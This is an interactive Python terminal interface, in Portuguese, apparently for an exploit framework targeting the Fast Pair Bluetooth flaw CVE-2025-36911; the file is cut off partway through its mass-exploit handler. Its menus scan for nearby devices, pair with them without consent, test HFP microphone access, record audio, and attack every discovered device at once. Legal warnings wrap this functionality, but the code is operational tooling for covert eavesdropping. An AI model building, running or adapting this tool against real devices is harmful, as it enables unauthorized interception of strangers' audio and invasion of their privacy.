#!/usr/bin/env python3
"""
WHISPER - Interface de Terminal Interativa
Framework de Exploração da CVE-2025-36911
"""

import asyncio
import os
import sys
import json
import time
import re
from datetime import datetime
from typing import List, Optional
import readline  # Melhor manipulação de entrada

# Adiciona o diretório atual ao path
sys.path.append(os.path.dirname(os.path.abspath(__file__)))

try:
    from fast_pair_exploit import FastPairExploitEngine, FastPairDevice
    ENGINE_AVAILABLE = True
except ImportError as e:
    print(f"Erro ao importar o motor de exploit: {e}")
    print("Certifique-se de que fast_pair_exploit.py existe no diretório atual")
    ENGINE_AVAILABLE = False


class WhisperTerminal:
    """
    Interface de terminal interativa para o WHISPER
    """

    def __init__(self):
        if ENGINE_AVAILABLE:
            self.engine = FastPairExploitEngine()
        else:
            self.engine = None

        self.current_devices: List[FastPairDevice] = []
        self.running = True
        self.last_scan_time = None

        # Cores do terminal
        self.COLOR = {
            'RED': '\033[91m',
            'GREEN': '\033[92m',
            'YELLOW': '\033[93m',
            'BLUE': '\033[94m',
            'MAGENTA': '\033[95m',
            'CYAN': '\033[96m',
            'WHITE': '\033[97m',
            'RESET': '\033[0m',
            'BOLD': '\033[1m'
        }

        # Verifica se o motor está disponível
        if not ENGINE_AVAILABLE:
            self.print_error("Motor de Exploit Fast Pair não disponível")
            self.print_error("Certifique-se de que fast_pair_exploit.py existe e as dependências estão instaladas")
            self.print_error("Necessário: pip3 install bleak cryptography")

    def clear_screen(self):
        """Limpa a tela do terminal"""
        os.system('clear' if os.name == 'posix' else 'cls')

    def print_banner(self):
        """Exibe o banner do WHISPER"""
        banner = f"""
{self.COLOR['CYAN']}{self.COLOR['BOLD']}
██╗    ██╗██╗  ██╗██╗███████╗██████╗ ███████╗██████╗
██║    ██║██║  ██║██║██╔════╝██╔══██╗██╔════╝██╔══██╗
██║ █╗ ██║███████║██║███████╗██████╔╝█████╗  ██████╔╝
██║███╗██║██╔══██║██║╚════██║██╔═══╝ ██╔══╝  ██╔══██╗
╚███╔███╔╝██║  ██║██║███████║██║     ███████╗██║  ██║
 ╚══╝╚══╝ ╚═╝  ╚═╝╚═╝╚══════╝╚═╝     ╚══════╝╚═╝  ╚═╝

{self.COLOR['RESET']}{self.COLOR['YELLOW']}
    Pesquisa em Inspeção de Hardware Sem Fio e Exploração de Protocolos de Segurança
    Framework de Exploração CVE-2025-36911 - Implementação Nativa para Linux
    Versão 1.0 | Apenas para Pesquisa de Segurança Autorizada
{self.COLOR['RESET']}
"""
        print(banner)

    def print_error(self, message: str):
        """Exibe mensagem de erro"""
        print(f"{self.COLOR['RED']}[!] {message}{self.COLOR['RESET']}")

    def print_success(self, message: str):
        """Exibe mensagem de sucesso"""
        print(f"{self.COLOR['GREEN']}[+] {message}{self.COLOR['RESET']}")

    def print_warning(self, message: str):
        """Exibe mensagem de aviso"""
        print(f"{self.COLOR['YELLOW']}[*] {message}{self.COLOR['RESET']}")

    def print_info(self, message: str):
        """Exibe mensagem informativa"""
        print(f"{self.COLOR['CYAN']}[i] {message}{self.COLOR['RESET']}")

    def display_ethical_warning(self) -> bool:
        """Exibe aviso ético e obtém confirmação"""
        self.clear_screen()

        warning = f"""
{self.COLOR['RED']}{self.COLOR['BOLD']}
╔══════════════════════════════════════════════════════════════════════╗
║                       AVISO ÉTICO EXTREMO                            ║
╚══════════════════════════════════════════════════════════════════════╝
{self.COLOR['RESET']}
O WHISPER explora a CVE-2025-36911, uma vulnerabilidade REAL no
protocolo Fast Pair do Google que permite:

{self.COLOR['RED']}• Pareamento não autorizado de dispositivos sem o consentimento do usuário
• Potencial acesso ao microfone via perfil HFP
• Bypass completo dos controles de segurança{self.COLOR['RESET']}

{self.COLOR['RED']}{self.COLOR['BOLD']}O USO NÃO AUTORIZADO É ILEGAL E PODE RESULTAR EM:{self.COLOR['RESET']}
• Crime de invasão de dispositivo informático
  (Art. 154-A do Código Penal — pena de 1 a 4 anos + multa)
• Interceptação de comunicações
  (Lei 9.296/96 — pena de 2 a 4 anos + multa)
• Ações civis por violação de privacidade e danos morais
• Sanções administrativas pela LGPD (Lei 13.709/2018)
• Consequências legais graves

{self.COLOR['YELLOW']}VOCÊ DEVE TER:{self.COLOR['RESET']}
1. Propriedade de TODOS os dispositivos alvo
2. Permissão escrita explícita para os testes
3. Conformidade com TODAS as leis aplicáveis
4. Autorização formal para pesquisa de segurança

{self.COLOR['RED']}Ao usar esta ferramenta, você aceita TOTAL responsabilidade por suas ações.{self.COLOR['RESET']}
"""
        print(warning)
        print(f"{self.COLOR['RED']}{'='*70}{self.COLOR['RESET']}")

        try:
            confirm = input(
                f"\n{self.COLOR['RED']}Deseja continuar 'S' para Sim / 'N' para Não para continuar: {self.COLOR['RESET']}"
            ).strip()
            return confirm == "s"
        except KeyboardInterrupt:
            return False

    def display_main_menu(self):
        """Exibe o menu principal interativo"""
        self.clear_screen()
        self.print_banner()

        # Mostra status
        if self.last_scan_time:
            print(f"{self.COLOR['CYAN']}Último scan: {self.last_scan_time}{self.COLOR['RESET']}")
            print(f"{self.COLOR['CYAN']}Dispositivos em memória: {len(self.current_devices)}{self.COLOR['RESET']}")

        print(f"\n{self.COLOR['BLUE']}{'='*70}{self.COLOR['RESET']}")
        print(f"{self.COLOR['BOLD']}MENU PRINCIPAL - FRAMEWORK DE EXPLORAÇÃO REAL{self.COLOR['RESET']}")
        print(f"{self.COLOR['BLUE']}{'='*70}{self.COLOR['RESET']}")

        print(f"\n{self.COLOR['GREEN']}1.{self.COLOR['RESET']}  Escanear Dispositivos Fast Pair")
        print(f"{self.COLOR['GREEN']}2.{self.COLOR['RESET']}  Scan Contínuo de Bluetooth (Todos os Dispositivos)")
        print(f"{self.COLOR['GREEN']}3.{self.COLOR['RESET']}  Selecionar Dispositivo Específico por Endereço")
        print(f"{self.COLOR['GREEN']}4.{self.COLOR['RESET']}  Ver Dispositivos Descobertos")
        print(f"{self.COLOR['GREEN']}5.{self.COLOR['RESET']}  Explorar Dispositivo Específico")
        print(f"{self.COLOR['GREEN']}6.{self.COLOR['RESET']}  Explorar Todos os Dispositivos")
        print(f"{self.COLOR['GREEN']}7.{self.COLOR['RESET']}  Testar Conexão HFP")
        print(f"{self.COLOR['GREEN']}8.{self.COLOR['RESET']}  Capturar Áudio (se HFP disponível)")
        print(f"{self.COLOR['GREEN']}9.{self.COLOR['RESET']}  Ver Histórico de Scans")
        print(f"{self.COLOR['GREEN']}10.{self.COLOR['RESET']} Limpar Lista de Dispositivos")
        print(f"{self.COLOR['GREEN']}0.{self.COLOR['RESET']}  Sair")
        print(f"\n{self.COLOR['BLUE']}{'='*70}{self.COLOR['RESET']}")

        return input(f"\n{self.COLOR['CYAN']}Selecione uma opção (0-10): {self.COLOR['RESET']}").strip()

    async def handle_continuous_scan(self):
        """Trata o scan contínuo de Bluetooth"""
        if not ENGINE_AVAILABLE:
            self.print_error("Motor de exploit não disponível")
            input(f"\n{self.COLOR['CYAN']}Pressione Enter para continuar...{self.COLOR['RESET']}")
            return

        self.clear_screen()
        self.print_banner()

        print(f"\n{self.COLOR['BLUE']}{'='*70}{self.COLOR['RESET']}")
        print(f"{self.COLOR['BOLD']}SCAN CONTÍNUO DE BLUETOOTH{self.COLOR['RESET']}")
        print(f"{self.COLOR['BLUE']}{'='*70}{self.COLOR['RESET']}")

        print(f"\n{self.COLOR['YELLOW']}Este scan mostrará TODOS os dispositivos Bluetooth")
        print(f"e destacará os dispositivos Fast Pair em vermelho.{self.COLOR['RESET']}")

        print(f"\n{self.COLOR['YELLOW']}Opções de duração do scan:{self.COLOR['RESET']}")
        print(f"{self.COLOR['GREEN']}1.{self.COLOR['RESET']} Scan curto (30 segundos)")
        print(f"{self.COLOR['GREEN']}2.{self.COLOR['RESET']} Scan médio (2 minutos)")
        print(f"{self.COLOR['GREEN']}3.{self.COLOR['RESET']} Scan longo (5 minutos)")
        print(f"{self.COLOR['GREEN']}4.{self.COLOR['RESET']} Contínuo (até ser parado)")
        print(f"{self.COLOR['GREEN']}5.{self.COLOR['RESET']} Voltar ao menu principal")

        choice = input(f"\n{self.COLOR['CYAN']}Selecione o tipo de scan: {self.COLOR['RESET']}").strip()

        if choice == "5":
            return

        duration = 30

        if choice == "1":
            duration = 30
        elif choice == "2":
            duration = 120
        elif choice == "3":
            duration = 300
        elif choice == "4":
            duration = 3600
            print(f"\n{self.COLOR['YELLOW']}Modo contínuo - executará por até 1 hora")
            print(f"Pressione Ctrl+C para parar antes{self.COLOR['RESET']}")

        try:
            self.print_info(f"Iniciando scan contínuo por {duration} segundos...")
            await asyncio.sleep(1)

            devices_found = await self.engine.continuous_scan(duration)

            self.current_devices = devices_found

            if devices_found:
                self.print_success(f"{len(devices_found)} dispositivo(s) Fast Pair encontrado(s) durante o scan contínuo!")
                self.last_scan_time = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
            else:
                self.print_warning("Nenhum dispositivo Fast Pair encontrado durante o scan contínuo")

        except KeyboardInterrupt:
            self.print_warning("Scan contínuo interrompido pelo usuário")
        except Exception as e:
            self.print_error(f"Scan contínuo falhou: {e}")
            import traceback
            traceback.print_exc()

        input(f"\n{self.COLOR['CYAN']}Pressione Enter para continuar...{self.COLOR['RESET']}")

    async def handle_target_device(self):
        """Trata a seleção de um dispositivo específico por endereço"""
        if not ENGINE_AVAILABLE:
            self.print_error("Motor de exploit não disponível")
            input(f"\n{self.COLOR['CYAN']}Pressione Enter para continuar...{self.COLOR['RESET']}")
            return

        self.clear_screen()
        self.print_banner()

        print(f"\n{self.COLOR['BLUE']}{'='*70}{self.COLOR['RESET']}")
        print(f"{self.COLOR['BOLD']}SELECIONAR DISPOSITIVO ESPECÍFICO{self.COLOR['RESET']}")
        print(f"{self.COLOR['BLUE']}{'='*70}{self.COLOR['RESET']}")

        print(f"\n{self.COLOR['YELLOW']}Digite o endereço MAC do dispositivo (formato: XX:XX:XX:XX:XX:XX){self.COLOR['RESET']}")
        print(f"{self.COLOR['YELLOW']}Ou digite 'scan' para procurar dispositivos próximos primeiro{self.COLOR['RESET']}")

        device_address = input(f"\n{self.COLOR['CYAN']}Endereço do dispositivo: {self.COLOR['RESET']}").strip().upper()

        if device_address.lower() == 'scan':
            print(f"\n{self.COLOR['YELLOW']}Realizando scan rápido (10 segundos)...{self.COLOR['RESET']}")
            devices = await self.engine.scan_devices(10)

            if devices:
                print(f"\n{self.COLOR['GREEN']}{len(devices)} dispositivo(s) encontrado(s):{self.COLOR['RESET']}")
                for i, device in enumerate(devices, 1):
                    print(f"{i}. {device.name} ({device.address})")

                try:
                    choice = int(input(f"\n{self.COLOR['CYAN']}Selecione o número do dispositivo: {self.COLOR['RESET']}"))
                    if 1 <= choice <= len(devices):
                        device_address = devices[choice - 1].address
                    else:
                        self.print_error("Seleção inválida")
                        return
                except ValueError:
                    self.print_error("Entrada inválida")
                    return
            else:
                self.print_warning("Nenhum dispositivo encontrado durante o scan")
                return

        # Valida o formato do MAC
        mac_pattern = re.compile(r'^([0-9A-F]{2}:){5}[0-9A-F]{2}$')

        if not mac_pattern.match(device_address):
            self.print_error("Formato de endereço MAC inválido")
            self.print_error("Formato esperado: XX:XX:XX:XX:XX:XX")
            input(f"\n{self.COLOR['CYAN']}Pressione Enter para continuar...{self.COLOR['RESET']}")
            return

        device_name = input(f"{self.COLOR['CYAN']}Nome do dispositivo (opcional): {self.COLOR['RESET']}").strip()

        print(f"\n{self.COLOR['YELLOW']}Selecionando dispositivo: {device_name or device_address}{self.COLOR['RESET']}")
        print(f"{self.COLOR['YELLOW']}Isso tentará conectar e analisar o dispositivo...{self.COLOR['RESET']}")

        try:
            results = await self.engine.target_specific_device(device_address, device_name)

            print(f"\n{self.COLOR['BLUE']}{'='*70}{self.COLOR['RESET']}")
            print(f"{self.COLOR['BOLD']}RESULTADOS DA SELEÇÃO{self.COLOR['RESET']}")
            print(f"{self.COLOR['BLUE']}{'='*70}{self.COLOR['RESET']}")

            if results.get("can_connect"):
                self.print_success(f"Conectado com sucesso a {device_address}")

                print(f"{self.COLOR['CYAN']}Serviços encontrados: {results.get('services_found', 0)}{self.COLOR['RESET']}")

                if results.get("is_fast_pair"):
                    self.print_success("DISPOSITIVO USA FAST PAIR!")

                    if results.get("exploit_results"):
                        exploit = results["exploit_results"]
                        if exploit.get("success"):
                            self.print_success("TENTATIVA DE EXPLOIT BEM-SUCEDIDA!")
                            print(f"{self.COLOR['GREEN']}Resultado: {exploit.get('exploit_result', 'Desconhecido')}{self.COLOR['RESET']}")
                        else:
                            self.print_warning("Tentativa de exploit concluída")
                            if exploit.get("exploit_result"):
                                print(f"{self.COLOR['YELLOW']}Resultado: {exploit.get('exploit_result')}{self.COLOR['RESET']}")
                else:
                    self.print_warning("Dispositivo não usa Fast Pair")

                    if results.get("services"):
                        print(f"\n{self.COLOR['CYAN']}Serviços do dispositivo:{self.COLOR['RESET']}")
                        for service in results["services"][:5]:
                            print(f"  • {service['uuid']}")
                            if service['description']:
                                print(f"    Descrição: {service['description']}")
                        if len(results["services"]) > 5:
                            print(f"  ... e mais {len(results['services']) - 5} serviços")
            else:
                self.print_error(f"Não foi possível conectar a {device_address}")
                if results.get("error"):
                    print(f"{self.COLOR['RED']}Erro: {results['error']}{self.COLOR['RESET']}")

            if results.get("steps"):
                print(f"\n{self.COLOR['CYAN']}Passos executados:{self.COLOR['RESET']}")
                for step in results["steps"]:
                    print(f"  • {step}")

        except Exception as e:
            self.print_error(f"Seleção falhou: {e}")
            import traceback
            traceback.print_exc()

        input(f"\n{self.COLOR['CYAN']}Pressione Enter para continuar...{self.COLOR['RESET']}")

    async def handle_scan(self):
        """Trata o scan REAL de dispositivos"""
        if not ENGINE_AVAILABLE:
            self.print_error("Motor de exploit não disponível")
            input(f"\n{self.COLOR['CYAN']}Pressione Enter para continuar...{self.COLOR['RESET']}")
            return

        self.clear_screen()
        self.print_banner()

        print(f"\n{self.COLOR['BLUE']}{'='*70}{self.COLOR['RESET']}")
        print(f"{self.COLOR['BOLD']}SCAN REAL DE DISPOSITIVOS FAST PAIR{self.COLOR['RESET']}")
        print(f"{self.COLOR['BLUE']}{'='*70}{self.COLOR['RESET']}")

        print(f"\n{self.COLOR['YELLOW']}Opções de duração do scan:{self.COLOR['RESET']}")
        print(f"{self.COLOR['GREEN']}1.{self.COLOR['RESET']} Scan Rápido (10 segundos)")
        print(f"{self.COLOR['GREEN']}2.{self.COLOR['RESET']} Scan Padrão (30 segundos)")
        print(f"{self.COLOR['GREEN']}3.{self.COLOR['RESET']} Scan Profundo (60 segundos)")
        print(f"{self.COLOR['GREEN']}4.{self.COLOR['RESET']} Duração personalizada")
        print(f"{self.COLOR['GREEN']}5.{self.COLOR['RESET']} Voltar ao menu principal")

        choice = input(f"\n{self.COLOR['CYAN']}Selecione o tipo de scan: {self.COLOR['RESET']}").strip()

        if choice == "5":
            return

        duration = 10

        if choice == "1":
            duration = 10
        elif choice == "2":
            duration = 30
        elif choice == "3":
            duration = 60
        elif choice == "4":
            try:
                duration = int(input(f"\n{self.COLOR['CYAN']}Digite a duração em segundos (1-300): {self.COLOR['RESET']}"))
                if duration < 1 or duration > 300:
                    self.print_error("A duração deve estar entre 1 e 300 segundos")
                    input(f"\n{self.COLOR['CYAN']}Pressione Enter para continuar...{self.COLOR['RESET']}")
                    return
            except ValueError:
                self.print_error("Duração inválida")
                input(f"\n{self.COLOR['CYAN']}Pressione Enter para continuar...{self.COLOR['RESET']}")
                return

        print(f"\n{self.COLOR['YELLOW']}Iniciando scan REAL de Fast Pair por {duration} segundos...{self.COLOR['RESET']}")
        print(f"{self.COLOR['YELLOW']}Pressione Ctrl+C para parar antes{self.COLOR['RESET']}")
        print()

        try:
            animation = ["[=     ]", "[ =    ]", "[  =   ]", "[   =  ]", "[    = ]", "[     =]", "[    = ]", "[   =  ]", "[  =   ]", "[ =    ]"]
            idx = 0

            scan_task = asyncio.create_task(self.engine.scan_devices(duration))

            start_time = time.time()
            while not scan_task.done():
                elapsed = time.time() - start_time
                if elapsed > duration:
                    break

                remaining = max(0, duration - elapsed)
                print(f"\r{self.COLOR['CYAN']}Escaneando {animation[idx % len(animation)]} {remaining:.0f}s restantes{self.COLOR['RESET']}", end="", flush=True)
                idx += 1
                await asyncio.sleep(0.1)

            self.current_devices = await scan_task

            self.last_scan_time = datetime.now().strftime("%Y-%m-%d %H:%M:%S")

            print(f"\r{' ' * 80}\r", end="")

            if self.current_devices:
                self.print_success(f"{len(self.current_devices)} dispositivo(s) Fast Pair REAL(IS) encontrado(s)!")
                print()

                for i, device in enumerate(self.current_devices, 1):
                    if "CRITICAL" in device.vulnerability_status or "HIGH" in device.vulnerability_status:
                        vuln_color = self.COLOR['RED']
                    elif "MEDIUM" in device.vulnerability_status:
                        vuln_color = self.COLOR['YELLOW']
                    else:
                        vuln_color = self.COLOR['GREEN']

                    print(f"{self.COLOR['GREEN']}{i}.{self.COLOR['RESET']} {device.name}")
                    print(f"   {self.COLOR['CYAN']}Endereço:{self.COLOR['RESET']} {device.address}")
                    print(f"   {self.COLOR['CYAN']}RSSI:{self.COLOR['RESET']} {device.rssi} dBm")
                    print(f"   {self.COLOR['CYAN']}Modelo:{self.COLOR['RESET']} {device.model_id}")
                    print(f"   {self.COLOR['CYAN']}Vulnerabilidade:{self.COLOR['RESET']} {vuln_color}{device.vulnerability_status}{self.COLOR['RESET']}")
                    print(f"   {self.COLOR['CYAN']}Pontuação:{self.COLOR['RESET']} {device.vulnerability_score}/100")
                    print()
            else:
                self.print_warning("Nenhum dispositivo Fast Pair encontrado")

        except KeyboardInterrupt:
            self.print_warning("Scan interrompido pelo usuário")
        except Exception as e:
            self.print_error(f"Scan falhou: {e}")
            import traceback
            traceback.print_exc()

        input(f"\n{self.COLOR['CYAN']}Pressione Enter para continuar...{self.COLOR['RESET']}")

    def handle_view_devices(self):
        """Exibe os dispositivos descobertos em detalhes"""
        if not self.current_devices:
            self.print_error("Nenhum dispositivo encontrado. Faça um scan primeiro.")
            input(f"\n{self.COLOR['CYAN']}Pressione Enter para continuar...{self.COLOR['RESET']}")
            return

        self.clear_screen()
        self.print_banner()

        print(f"\n{self.COLOR['BLUE']}{'='*70}{self.COLOR['RESET']}")
        print(f"{self.COLOR['BOLD']}DISPOSITIVOS DESCOBERTOS ({len(self.current_devices)}){self.COLOR['RESET']}")
        print(f"{self.COLOR['BLUE']}{'='*70}{self.COLOR['RESET']}")

        for i, device in enumerate(self.current_devices, 1):
            if "CRITICAL" in device.vulnerability_status or "HIGH" in device.vulnerability_status:
                vuln_color = self.COLOR['RED']
            elif "MEDIUM" in device.vulnerability_status:
                vuln_color = self.COLOR['YELLOW']
            else:
                vuln_color = self.COLOR['GREEN']

            print(f"\n{self.COLOR['GREEN']}{'='*50}{self.COLOR['RESET']}")
            print(f"{self.COLOR['BOLD']}Dispositivo #{i}: {device.name}{self.COLOR['RESET']}")
            print(f"{self.COLOR['GREEN']}{'='*50}{self.COLOR['RESET']}")

            print(f"{self.COLOR['CYAN']}Endereço MAC:{self.COLOR['RESET']} {device.address}")
            print(f"{self.COLOR['CYAN']}RSSI:{self.COLOR['RESET']} {device.rssi} dBm")
            print(f"{self.COLOR['CYAN']}ID do Modelo:{self.COLOR['RESET']} {device.model_id}")
            print(f"{self.COLOR['CYAN']}Flags:{self.COLOR['RESET']} 0x{device.flags:02X} ({device.flags:08b})")
            print(f"{self.COLOR['CYAN']}Potência TX:{self.COLOR['RESET']} {device.tx_power}")
            print(f"{self.COLOR['CYAN']}Descoberto em:{self.COLOR['RESET']} {device.discovered_at}")
            print(f"{self.COLOR['CYAN']}Vulnerabilidade:{self.COLOR['RESET']} {vuln_color}{device.vulnerability_status}{self.COLOR['RESET']}")
            print(f"{self.COLOR['CYAN']}Pontuação:{self.COLOR['RESET']} {device.vulnerability_score}/100")

            if device.vulnerability_reasons:
                print(f"{self.COLOR['CYAN']}Motivos:{self.COLOR['RESET']}")
                for reason in device.vulnerability_reasons:
                    print(f"  • {reason}")

            if device.manufacturer_data:
                print(f"{self.COLOR['CYAN']}Dados do Fabricante:{self.COLOR['RESET']}")
                for mfg_id, data in device.manufacturer_data.items():
                    print(f"  {mfg_id}: {data}")

            if device.services:
                print(f"{self.COLOR['CYAN']}Serviços:{self.COLOR['RESET']}")
                for service in device.services[:5]:
                    print(f"  {service}")
                if len(device.services) > 5:
                    print(f"  ... e mais {len(device.services) - 5}")

        print(f"\n{self.COLOR['BLUE']}{'='*70}{self.COLOR['RESET']}")
        input(f"\n{self.COLOR['CYAN']}Pressione Enter para continuar...{self.COLOR['RESET']}")

    async def handle_exploit_device(self):
        """Trata o exploit REAL de um dispositivo específico"""
        if not ENGINE_AVAILABLE:
            self.print_error("Motor de exploit não disponível")
            input(f"\n{self.COLOR['CYAN']}Pressione Enter para continuar...{self.COLOR['RESET']}")
            return

        if not self.current_devices:
            self.print_error("Nenhum dispositivo encontrado. Faça um scan primeiro.")
            input(f"\n{self.COLOR['CYAN']}Pressione Enter para continuar...{self.COLOR['RESET']}")
            return

        self.clear_screen()
        self.print_banner()

        print(f"\n{self.COLOR['BLUE']}{'='*70}{self.COLOR['RESET']}")
        print(f"{self.COLOR['BOLD']}EXPLOIT REAL DE DISPOSITIVO - CVE-2025-36911{self.COLOR['RESET']}")
        print(f"{self.COLOR['BLUE']}{'='*70}{self.COLOR['RESET']}")

        print(f"\n{self.COLOR['YELLOW']}Selecione o dispositivo para explorar:{self.COLOR['RESET']}")
        for i, device in enumerate(self.current_devices, 1):
            if "CRITICAL" in device.vulnerability_status or "HIGH" in device.vulnerability_status:
                vuln_color = self.COLOR['RED']
            elif "MEDIUM" in device.vulnerability_status:
                vuln_color = self.COLOR['YELLOW']
            else:
                vuln_color = self.COLOR['GREEN']

            print(f"{self.COLOR['GREEN']}{i}.{self.COLOR['RESET']} {device.name} ({device.address})")
            print(f"   Modelo: {device.model_id}, RSSI: {device.rssi}dBm")
            print(f"   Vulnerabilidade: {vuln_color}{device.vulnerability_status}{self.COLOR['RESET']}")
            print()

        print(f"{self.COLOR['GREEN']}0.{self.COLOR['RESET']} Voltar ao menu principal")

        try:
            choice = int(input(f"\n{self.COLOR['CYAN']}Selecione o número do dispositivo: {self.COLOR['RESET']}"))

            if choice == 0:
                return

            if 1 <= choice <= len(self.current_devices):
                device = self.current_devices[choice - 1]

                print(f"\n{self.COLOR['BLUE']}{'='*70}{self.COLOR['RESET']}")
                print(f"{self.COLOR['BOLD']}ALVO SELECIONADO{self.COLOR['RESET']}")
                print(f"{self.COLOR['BLUE']}{'='*70}{self.COLOR['RESET']}")
                print(f"{self.COLOR['CYAN']}Nome:{self.COLOR['RESET']} {device.name}")
                print(f"{self.COLOR['CYAN']}Endereço:{self.COLOR['RESET']} {device.address}")
                print(f"{self.COLOR['CYAN']}ID do Modelo:{self.COLOR['RESET']} {device.model_id}")
                print(f"{self.COLOR['CYAN']}Vulnerabilidade:{self.COLOR['RESET']} {device.vulnerability_status}")
                print(f"{self.COLOR['CYAN']}Pontuação:{self.COLOR['RESET']} {device.vulnerability_score}/100")

                print(f"\n{self.COLOR['RED']}{'='*70}{self.COLOR['RESET']}")
                print(f"{self.COLOR['RED']}{self.COLOR['BOLD']}⚠️  TENTATIVA DE EXPLOIT REAL - AVISO LEGAL ⚠️{self.COLOR['RESET']}")
                print(f"{self.COLOR['RED']}{'='*70}{self.COLOR['RESET']}")
                print(f"\n{self.COLOR['YELLOW']}Isso tentará a exploração REAL da CVE-2025-36911")
                print(f"Pode:")
                print(f"• Parear com o dispositivo sem consentimento do usuário")
                print(f"• Estabelecer conexão HFP para acesso ao microfone")
                print(f"• Potencialmente capturar áudio do dispositivo")
                print(f"\n{self.COLOR['RED']}USE APENAS EM DISPOSITIVOS QUE VOCÊ POSSUI OU TEM PERMISSÃO PARA TESTAR!{self.COLOR['RESET']}")
                print(f"{self.COLOR['RED']}O USO NÃO AUTORIZADO É ILEGAL!{self.COLOR['RESET']}")

                confirm = input(f"\n{self.COLOR['RED']}Digite 'EXPLOIT' para prosseguir: {self.COLOR['RESET']}").strip()

                if confirm == "EXPLOIT":
                    print(f"\n{self.COLOR['YELLOW']}Iniciando tentativa de exploit REAL...{self.COLOR['RESET']}")

                    results = await self.engine.exploit_device(device.address, device.name)

                    print(f"\n{self.COLOR['BLUE']}{'='*70}{self.COLOR['RESET']}")
                    print(f"{self.COLOR['BOLD']}RESULTADOS DO EXPLOIT{self.COLOR['RESET']}")
                    print(f"{self.COLOR['BLUE']}{'='*70}{self.COLOR['RESET']}")

                    if results.get("success"):
                        self.print_success("EXPLOIT REAL BEM-SUCEDIDO!")
                        self.print_success("O dispositivo pode ter sido pareado sem consentimento do usuário")

                        if results.get("exploit_result"):
                            print(f"{self.COLOR['GREEN']}Resultado: {results['exploit_result']}{self.COLOR['RESET']}")

                        hfp_test = input(f"\n{self.COLOR['CYAN']}Testar conexão HFP para acesso ao microfone? (s/n): {self.COLOR['RESET']}").lower()
                        if hfp_test == 's':
                            print(f"\n{self.COLOR['YELLOW']}Testando conexão HFP...{self.COLOR['RESET']}")
                            hfp_results = await self.engine.test_hfp_connection(device.address)

                            if hfp_results.get("audio_access"):
                                self.print_success("ACESSO DE ÁUDIO HFP CONFIRMADO!")
                                self.print_warning("⚠️  O ACESSO AO MICROFONE PODE SER POSSÍVEL!")

                                capture_test = input(f"\n{self.COLOR['CYAN']}Tentar captura de áudio? (s/n): {self.COLOR['RESET']}").lower()
                                if capture_test == 's':
                                    duration = input(f"{self.COLOR['CYAN']}Duração da captura em segundos (1-30): {self.COLOR['RESET']}").strip()
                                    try:
                                        duration = int(duration) if duration else 10
                                        duration = max(1, min(30, duration))

                                        print(f"\n{self.COLOR['YELLOW']}Tentando captura de áudio por {duration} segundos...{self.COLOR['RESET']}")
                                        capture_results = await self.engine.capture_audio(device.address, duration)

                                        if capture_results.get("capture_success"):
                                            self.print_success(f"CAPTURA DE ÁUDIO BEM-SUCEDIDA!")
                                            print(f"{self.COLOR['GREEN']}Áudio salvo em: {capture_results['audio_file']}{self.COLOR['RESET']}")
                                            print(f"{self.COLOR['GREEN']}Tamanho do arquivo: {capture_results.get('file_size', 0)} bytes{self.COLOR['RESET']}")
                                        else:
                                            self.print_warning("Captura de áudio falhou")
                                            if capture_results.get("error"):
                                                print(f"{self.COLOR['YELLOW']}Erro: {capture_results['error']}{self.COLOR['RESET']}")

                                    except ValueError:
                                        self.print_error("Duração inválida")
                            else:
                                self.print_warning("Acesso HFP não disponível")
                                if hfp_results.get("error"):
                                    print(f"{self.COLOR['YELLOW']}Erro: {hfp_results['error']}{self.COLOR['RESET']}")

                    else:
                        self.print_warning("Tentativa de exploit concluída")
                        if results.get("exploit_result"):
                            print(f"{self.COLOR['YELLOW']}Resultado: {results['exploit_result']}{self.COLOR['RESET']}")

                        if results.get("error"):
                            print(f"{self.COLOR['RED']}Erro: {results['error']}{self.COLOR['RESET']}")

                    if results.get("steps"):
                        print(f"\n{self.COLOR['CYAN']}Passos executados:{self.COLOR['RESET']}")
                        for step in results["steps"]:
                            print(f"  • {step}")

                else:
                    self.print_warning("Exploit cancelado")

            else:
                self.print_error("Número de dispositivo inválido")

        except ValueError:
            self.print_error("Entrada inválida")
        except Exception as e:
            self.print_error(f"Erro: {e}")
            import traceback
            traceback.print_exc()

        input(f"\n{self.COLOR['CYAN']}Pressione Enter para continuar...{self.COLOR['RESET']}")

    async def handle_exploit_all(self):
        """Trata o exploit REAL de todos os dispositivos"""
        if not ENGINE_AVAILABLE:
            self.print_error("Motor de exploit não disponível")
            input(f"\n{self.COLOR['CYAN']}Pressione Enter para continuar...{self.COLOR['RESET']}")
            return

        if not self.current_devices:
            self.print_error("Nenhum dispositivo encontrado. Faça um scan primeiro.")
            input(f"\n{self.COLOR['CYAN']}Pressione Enter para continuar...{self.COLOR['RESET']}")
            return

        self.clear_screen()
        self.print_banner()

        print(f"\n{self.COLOR['BLUE']}{'='*70}{self.COLOR['RESET']}")
        print(f"{self.COLOR['BOLD']}EXPLOIT EM MASSA - TODOS OS DISPOSITIVOS{self.COLOR['RESET']}")
        print(f"{self.COLOR['BLUE']}{'='*70}{self.COLOR['RESET']}")

        critical_count = sum(1 for d in self.current_devices if "CRITICAL" in d.vulnerability_status)
        high_count = sum(1 for d in self.current_devices if "HIGH" in d.vulnerability_status)
        medium_count = sum(1 for d in self.current_devices if "MEDIUM" in d.vulnerability_status)

        print(f"\n{self.COLOR['YELLOW']}Dispositivos a explorar: {len(self.current_devices)}{self.COLOR['RESET']}")
        print(f"{self.COLOR['RED']}Vulnerabilidade CRÍTICA: {critical_count}{self.COLOR['RESET']}")
        print(f"{self.COLOR['YELLOW']}Vulnerabilidade ALTA: {high_count}{self.COLOR['RESET']}")
        print(f"{self.COLOR['GREEN']}Vulnerabilidade MÉDIA: {medium_count}{self.COLOR['RESET']}")

        print(f"\n{self.COLOR['RED']}{'='*70}{self.COLOR['RESET']}")
        print(f"{self.COLOR['RED']}{self.COLOR['BOLD']}⚠️  EXPLOIT EM MASSA - AVISO LEGAL EXTREMO ⚠️{self.COLOR['RESET']}")
        print(f"{self.COLOR['RED']}{'='*70}{self.COLOR['RESET']}")
        print(f"\n{self.COLOR['YELLOW']}Isso tentará explorar TODOS os {len(self.current_devices)} dispositivos!")
        print(f"Pode:")
        print(f"• Parear com MÚLTIPLOS dispositivos sem consentimento")
        print(f"• Estabelecer conexões HFP com vários dispositivos")
        print(f"• Potencialmente capturar áudio de dispositivos vulneráveis")
        print(f"\n{self.COLOR['RED']}USE APENAS EM DISPOSITIVOS QUE VOCÊ POSSUI OU TEM PERMISSÃO PARA TESTAR!{self.COLOR['RESET']}")
        print(f"{self.COLOR['RED']}O USO NÃO AUTORIZADO É ILEGAL!{self.COLOR['RESET']}")

